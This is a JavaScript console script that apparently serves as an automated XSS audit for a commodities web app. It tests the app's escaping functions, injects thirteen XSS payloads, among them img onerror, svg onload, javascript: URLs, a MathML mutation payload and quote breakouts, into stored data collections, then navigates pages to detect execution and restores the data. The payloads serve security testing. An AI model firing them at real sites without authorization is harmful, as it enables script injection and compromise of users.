// ============================================================
// SURAGRO v4 — Full Automated XSS Audit
// Paste this entire script into the browser console on smcommodities.com
// It will: inject payloads into all collections, trigger all page renders,
// check for XSS execution, test sanitization functions, and report results.
// ============================================================

(async function fullXSSAudit() {
    console.log("%c=== SURAGRO v4 FULL XSS AUDIT ===", "color: red; font-size: 16px;");
    console.log("Started:", new Date().toISOString());

    // Backup
    const backup = localStorage.getItem('suragro15');
    let db;
    try { db = JSON.parse(backup) || {}; } catch { db = {}; }
    const dbBackup = JSON.stringify(db);

    const results = [];
    let xssCount = 0;

    // ---- PHASE 1: Test sanitization functions ----
    console.log("\n%c[PHASE 1] Testing sanitization functions", "color: orange; font-weight: bold;");

    const testStr = '<img src=x onerror=alert(1)>';
    const dangerousChars = ['<', '>', '"', "'", '&'];

    if (typeof esc === 'function') {
        const escaped = esc(testStr);
        const unescaped = dangerousChars.filter(c => escaped.includes(c) && c !== "'");
        console.log("  esc() input:", testStr);
        console.log("  esc() output:", escaped);
        if (unescaped.length > 0) {
            console.log("%c  🔴 esc() DOES NOT ESCAPE: " + unescaped.join(' '), "color: red;");
            results.push({ test: 'esc() function', vulnerable: true, detail: 'Does not escape: ' + unescaped.join(' ') });
        } else {
            console.log("  ✅ esc() escapes dangerous chars");
            results.push({ test: 'esc() function', vulnerable: false, detail: 'OK' });
        }
    } else {
        console.log("  ⚠️  esc() not found");
    }

    if (typeof icSafe === 'function') {
        const cleaned = icSafe(testStr);
        console.log("  icSafe() input:", testStr);
        console.log("  icSafe() output:", cleaned);
        if (cleaned.includes('<img') || cleaned.includes('onerror')) {
            console.log("%c  🔴 icSafe() ALLOWS DANGEROUS HTML THROUGH", "color: red;");
            results.push({ test: 'icSafe() function', vulnerable: true, detail: 'Allows img/onerror through' });
        } else {
            results.push({ test: 'icSafe() function', vulnerable: false, detail: 'OK' });
        }

        // Test the class attribute bypass
        const bypassTest = '<i class=ic-test onmouseover=alert(1)></i>';
        const bypassResult = icSafe(bypassTest);
        console.log("  icSafe() bypass input:", bypassTest);
        console.log("  icSafe() bypass output:", bypassResult);
        if (bypassResult.includes('onmouseover')) {
            console.log("%c  🔴 icSafe() CLASS BYPASS: event handler passes through", "color: red;");
            results.push({ test: 'icSafe() class bypass', vulnerable: true, detail: 'Event handlers in <i> tags pass through' });
        } else {
            results.push({ test: 'icSafe() class bypass', vulnerable: false, detail: 'OK' });
        }
    } else {
        console.log("  ⚠️  icSafe() not found");
    }

    // ---- PHASE 2: innerHTML audit ----
    console.log("\n%c[PHASE 2] Scanning DOM for innerHTML usage", "color: orange; font-weight: bold;");

    const allScripts = document.querySelectorAll('script');
    let innerHTMLCount = 0;
    let textContentCount = 0;
    allScripts.forEach(s => {
        const code = s.textContent;
        const ihMatches = code.match(/\.innerHTML\s*[=+]/g);
        const tcMatches = code.match(/\.textContent\s*[=+]/g);
        if (ihMatches) innerHTMLCount += ihMatches.length;
        if (tcMatches) textContentCount += tcMatches.length;
    });
    console.log("  innerHTML assignments found:", innerHTMLCount);
    console.log("  textContent assignments found:", textContentCount);
    if (innerHTMLCount > 50) {
        console.log("%c  🔴 HIGH innerHTML usage (" + innerHTMLCount + ") — large XSS attack surface", "color: red;");
    }
    results.push({ test: 'innerHTML count', vulnerable: innerHTMLCount > 50, detail: innerHTMLCount + ' innerHTML vs ' + textContentCount + ' textContent' });

    // ---- PHASE 3: Inject XSS into every data collection ----
    console.log("\n%c[PHASE 3] Injecting XSS payloads into all data collections", "color: orange; font-weight: bold;");

    const payloads = [
        { name: 'img-onerror', value: '<img src=x onerror=window.__xss_fired="img-onerror">' },
        { name: 'svg-onload', value: '<svg onload=window.__xss_fired="svg-onload">' },
        { name: 'details-toggle', value: '<details open ontoggle=window.__xss_fired="details-toggle"><summary>x</summary></details>' },
        { name: 'body-onload', value: '<body onload=window.__xss_fired="body-onload">' },
        { name: 'iframe-src', value: '<iframe src=javascript:window.__xss_fired="iframe-src">' },
        { name: 'marquee', value: '<marquee onstart=window.__xss_fired="marquee">x</marquee>' },
        { name: 'input-onfocus', value: '<input onfocus=window.__xss_fired="input-onfocus" autofocus>' },
        { name: 'select-onfocus', value: '<select onfocus=window.__xss_fired="select-onfocus" autofocus>' },
        { name: 'textarea-onfocus', value: '<textarea onfocus=window.__xss_fired="textarea-onfocus" autofocus>' },
        { name: 'a-href-js', value: '<a href=javascript:window.__xss_fired="a-href-js">click</a>' },
        { name: 'math-xlink', value: '<math><mtext><table><mglyph><svg><mtext><textarea><path id=x xmlns:xlink=http://www.w3.org/1999/xlink xlink:href=javascript:window.__xss_fired="math-xlink"></textarea></mtext></svg></mglyph></table></mtext></math>' },
        { name: 'dblquote-break', value: '"><img src=x onerror=window.__xss_fired="dblquote-break">' },
        { name: 'sglquote-break', value: "'/><img src=x onerror=window.__xss_fired='sglquote-break'>" },
    ];

    // Collections to inject into
    const collections = [
        { name: 'compras', template: (p) => ({ id:'xss-'+p.name, num:p.value, proveedor:p.value, producto:p.value, cantidad:1000, precio:450, moneda:'USD', notas:p.value }) },
        { name: 'ventas', template: (p) => ({ id:'xss-'+p.name, num:p.value, comprador:p.value, producto:p.value, cantidad:1000, precio:450, moneda:'USD', notas:p.value }) },
        { name: 'contactos', template: (p) => ({ id:'xss-'+p.name, nombre:p.value, empresa:p.value, email:'test@test.com', telefono:p.value, notas:p.value }) },
        { name: 'logistica', template: (p) => ({ id:'xss-'+p.name, chofer:p.value, placa:p.value, origen:p.value, destino:p.value, notas:p.value }) },
        { name: 'gastos', template: (p) => ({ id:'xss-'+p.name, concepto:p.value, proveedor:p.value, monto:100, moneda:'USD', notas:p.value }) },
        { name: 'maritimo', template: (p) => ({ id:'xss-'+p.name, buque:p.value, booking:p.value, bl:p.value, puerto:p.value, notas:p.value }) },
        { name: 'insumos', template: (p) => ({ id:'xss-'+p.name, nombre:p.value, proveedor:p.value, cantidad:100, notas:p.value }) },
        { name: 'subcontratos', template: (p) => ({ id:'xss-'+p.name, num:p.value, proveedor:p.value, notas:p.value }) },
        { name: 'liquidaciones', template: (p) => ({ id:'xss-'+p.name, chofer:p.value, ruta:p.value, monto:100, notas:p.value }) },
    ];

    // Get all navigable pages
    const pages = [];
    if (typeof inits === 'object') {
        Object.keys(inits).forEach(p => pages.push(p));
    } else {
        // Fallback: find page elements
        document.querySelectorAll('[id^="pg-"]').forEach(el => {
            pages.push(el.id.replace('pg-', ''));
        });
    }
    console.log("  Found pages:", pages.join(', '));

    for (const payload of payloads) {
        console.log(`  Testing payload: ${payload.name}`);
        window.__xss_fired = false;

        // Inject into all collections
        for (const coll of collections) {
            if (!db[coll.name]) db[coll.name] = [];
            db[coll.name].push(coll.template(payload));
        }
        localStorage.setItem('suragro15', JSON.stringify(db));

        // Navigate to every page to trigger renders
        for (const page of pages) {
            try {
                if (typeof nav === 'function') nav(page);
                await new Promise(r => setTimeout(r, 150));
                if (window.__xss_fired) break;
            } catch(e) {}
        }

        // Also try forcing table re-renders
        try {
            document.querySelectorAll('table tbody').forEach(tb => {
                // Trigger a repaint
                tb.style.display = 'none';
                tb.offsetHeight;
                tb.style.display = '';
            });
        } catch(e) {}

        await new Promise(r => setTimeout(r, 200));

        if (window.__xss_fired) {
            xssCount++;
            console.log(`%c  🔴 XSS FIRED: ${payload.name} (via ${window.__xss_fired})`, "color: red; font-weight: bold;");
            results.push({ test: 'Payload: ' + payload.name, vulnerable: true, detail: 'Fired via: ' + window.__xss_fired });
        } else {
            console.log(`  ✅ ${payload.name}: no execution`);
            results.push({ test: 'Payload: ' + payload.name, vulnerable: false, detail: 'No execution' });
        }

        // Clean up injected records
        for (const coll of collections) {
            if (db[coll.name]) {
                db[coll.name] = db[coll.name].filter(r => r.id !== 'xss-' + payload.name);
            }
        }
    }

    // ---- PHASE 4: Test PDF extraction simulation ----
    console.log("\n%c[PHASE 4] Testing innerHTML sinks directly", "color: orange; font-weight: bold;");

    // Find all elements that currently have innerHTML with user data
    const allElements = document.querySelectorAll('td, th, span, div, p, label, h1, h2, h3, h4, h5, li');
    let elementsWithHTML = 0;
    let elementsWithScriptable = 0;
    allElements.forEach(el => {
        if (el.children.length > 0 && el.innerHTML !== el.textContent) {
            elementsWithHTML++;
        }
        if (el.innerHTML.match(/on\w+=/i)) {
            elementsWithScriptable++;
        }
    });
    console.log("  Elements with HTML content:", elementsWithHTML);
    console.log("  Elements with event handlers in HTML:", elementsWithScriptable);
    if (elementsWithScriptable > 0) {
        console.log("%c  🔴 Found elements with inline event handlers — possible XSS", "color: red;");
    }

    // ---- PHASE 5: Check for DOM clobbering opportunities ----
    console.log("\n%c[PHASE 5] DOM Clobbering check", "color: orange; font-weight: bold;");
    const forms = document.querySelectorAll('form');
    const namedElements = document.querySelectorAll('[name]');
    console.log("  Forms found:", forms.length);
    console.log("  Named elements:", namedElements.length);
    // Check if any named element shadows a global
    const globals = ['alert', 'confirm', 'prompt', 'fetch', 'XMLHttpRequest', 'localStorage', 'document', 'window'];
    namedElements.forEach(el => {
        if (globals.includes(el.getAttribute('name'))) {
            console.log(`%c  🔴 DOM Clobbering: element with name="${el.getAttribute('name')}" shadows global`, "color: red;");
            results.push({ test: 'DOM Clobbering', vulnerable: true, detail: 'name=' + el.getAttribute('name') });
        }
    });

    // ---- RESTORE & REPORT ----
    localStorage.setItem('suragro15', dbBackup);
    console.log("\n%c[*] Original data restored", "color: green;");

    console.log("\n%c=== FINAL REPORT ===", "color: red; font-size: 16px;");
    console.table(results);

    const vulns = results.filter(r => r.vulnerable);
    if (vulns.length > 0) {
        console.log(`\n%c🔴 ${vulns.length} VULNERABILITIES FOUND:`, "color: red; font-size: 14px;");
        vulns.forEach(v => console.log(`  - ${v.test}: ${v.detail}`));
    } else {
        console.log("\n%c✅ No XSS execution detected via automated testing", "color: green; font-size: 14px;");
        console.log("   Note: Manual testing with Burp Suite is still recommended");
        console.log("   The app has " + innerHTMLCount + " innerHTML calls — some may be reachable via paths not tested here");
    }

    console.log("\nCompleted:", new Date().toISOString());
    console.log("=== END AUDIT ===");
})();
